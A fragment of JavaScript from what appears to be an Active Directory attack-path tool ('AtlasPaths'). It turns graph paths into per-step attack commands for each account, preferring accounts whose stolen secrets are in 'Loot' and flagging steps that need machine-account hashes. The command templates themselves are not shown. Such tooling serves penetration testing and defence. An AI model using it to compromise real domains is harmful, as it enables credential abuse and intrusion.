    env = env || {};
    if (!p) return [];
    const dc = env.dcIp || '$DC_IP';
    const nameOf = i => {
      const n = G.nodes[i];
      if (n.type === 'User' || n.type === 'Computer') return n.sam || n.name;
      return String(n.name || '').split('@')[0];
    };
    const hostOf = i => (env.ipFor && env.ipFor(i)) || String(G.nodes[i].name || '').toLowerCase();
    const reset = new Set();
    const line = (s, who, r) => {
      const command = oneStep(G, s, who, env, r, dc, nameOf, hostOf);
      if (!command) return null;
      const inLoot = !!(env.secretFor && env.secretFor(who)) || r.has(who);
      const n = G.nodes[who];
      const warn = n.type === 'Computer' && !inLoot
        ? `Needs ${nameOf(who)} machine-account hash - not substitutable from Loot unless you already own ${String(nameOf(who)).replace(/\$$/, '').toUpperCase()} (chicken-and-egg)` : '';
      return {who, label: nameOf(who), command, inLoot, active: env.activeNode === who, warn};
    };
    return p.steps.map((s, k) => {
      const a = actorOf(G, p, k);
      if (isAccount(G, a)) { const l = line(s, a, reset); return l ? [l] : null; }
      const members = [...G.membersOf(a)].filter(m => isAccount(G, m) && G.nodes[m].enabled !== false);
      const lines = members.map(m => line(s, m, new Set())).filter(Boolean);
      lines.sort((x, y) => (y.active - x.active) || (y.inLoot - x.inLoot) || (x.warn ? 1 : 0) - (y.warn ? 1 : 0) || x.label.localeCompare(y.label));
      return lines.length ? lines : null;
    });
  }

  const byId = Object.fromEntries(QUERIES.map(q => [q.id, q]));
  function run(id, G, ctx) {
    const q = byId[id];
    if (!q) throw new Error('unknown query ' + id);
    ctx = ctx || {};
    return result(q, q.run(G, ctx), ctx);
  }

  const api = {QUERIES, NEXT, run, diagnose, collectWhy, stepCommands, stepCommandSets, DEFAULT_TEMPLATE, outboundControl, nonDefaultGroups};
  if (typeof module === 'object' && module.exports) module.exports = api;
  else (root.AtlasPaths = root.AtlasPaths || {}).queries = api;
})(typeof window !== 'undefined' ? window : globalThis);
